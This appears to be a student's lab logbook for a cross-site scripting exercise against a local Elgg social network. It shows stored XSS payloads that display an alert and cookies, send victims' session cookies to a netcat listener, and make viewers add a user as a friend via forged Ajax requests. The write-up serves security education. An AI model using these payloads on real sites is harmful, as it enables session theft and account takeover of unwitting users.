# Question 1

## Lab Environment Setup

- As the websites for this lab are hosted by the container 10.9.0.5, we mapped them to this IP address by adding the entries to /etc/hosts.

![Image 2](/assets/LOGBOOK7/7_after_setup.png)

- We started docker containers using `docker-compose up -d`.

![Image 3](/assets/LOGBOOK7/7_docker.png)

## Task 1 - Posting a Malicious Message to Display an Alert Window

- The following JavaScript code was added to Samy's profile in 'About me' section using 'Edit HTML' option.

```bash
<script>alert('XSS');</script>
```

- After logging in as Charlie and viewing Samy's profile, an alert message with 'XSS' was successfully displayed, confirming the vulnerability.

![Image 5](/assets/LOGBOOK7/7_task1_result.png)

## Task 2 - Posting a Malicious Message to Display Cookies

- Samy's profile was edited with a script to retrieve and display the victim's cookies.

```bash
<script>alert(document.cookie);</script>
```

- We logged in as Charlie again and viewed Samy's account. An alert message containing Charlie's cookies was displayed.

![Image 7](/assets/LOGBOOK7/7_task2_result.png)

## Task 3 - Stealing Cookies from the Victim’s Machine

- In this task, the main goal is to enable the attacker to steal the victim's cookies. Therefore, instead of only displaying the victim's cookies in an alert message as we did previously, we forced the browser to send those cookies to the attacker.

- The attacker ran a netcat listener on the host machine (10.9.0.1) on port 5555 to capture the incoming HTTP request.

```bash
$ nc -lknv 5555
Listening on 0.0.0.0 5555
``` 

- In order to do so, we inserted a script in Samy's profile with an `<img>` tag and its `src` attribute pointing to the attacker's machine.

```bash
<script>document.write('<img src="http://10.9.0.1:5555?c=' + escape(document.cookie) + '" >');</script>
```

- Once script is executed, browser tries to load the image from the URL specied in `src` and, as a result of that, sends a HTTP GET request to attacker's machine containing the victim's cookies.

- When Charlie viewed Samy's profile, the netcat listener successfully captured the HTTP request containing Charlie's session cookies.

![Image 9](/assets/LOGBOOK7/7_task3_result.png)

## Task 4 - Becoming the Victim’s Friend

- The objective of this Task was to add Samy as friend to any user that views his profile.

- In order to do that we needed to know what URL is sent to the server when user adds Samy. Therefore, we logged in as Charlie and added Samy as a friend. After that, we inspected the HTTP request that as sent to the browser using 'Developer Tools' to know which URL we should use in our malicious script code.

![Image 11](/assets/LOGBOOK7/7_task4_url.png)

- From the code provided to us in the lab guide, we modified the `var sendurl` with our target URL and added `Ajax.withCredentials=false;` to bypass the browser's strict Same-Origin Policy (SOP) enforcement.

```bash
<script type="text/javascript">
window.onload = function () {
    var Ajax=null;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    var sendurl="/action/friends/add?friend=59" + ts + token; 
    Ajax=new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.withCredentials=false;
    Ajax.send();
}
</script>
```

- We edited Samy's 'About me' section with code above and logged in as Alice to check if script was working as expected.

- Alice's friend list was initially empty.

![Image 12](/assets/LOGBOOK7/7_task4_initial_friends.png)

- After viewing Samy's profile, Samy was added to Alice's friend list.

![Image 13](/assets/LOGBOOK7/7_task4_view_samy.png)

![Image 14](/assets/LOGBOOK7/7_task4_friends.png)

### Question 1 -  Explain the purpose of Lines 1 and 2, why are they are needed?

### Question 2 - If the Elgg application only provide the Editor mode for the "About you" field, can you still launch a successful attack?


# Question 2

- The attack is an example of Stored XSS because the malicious script is permanently saved on the server via an attacker's input, and is executed by the victim's browser whenever the server renders the infected profile element.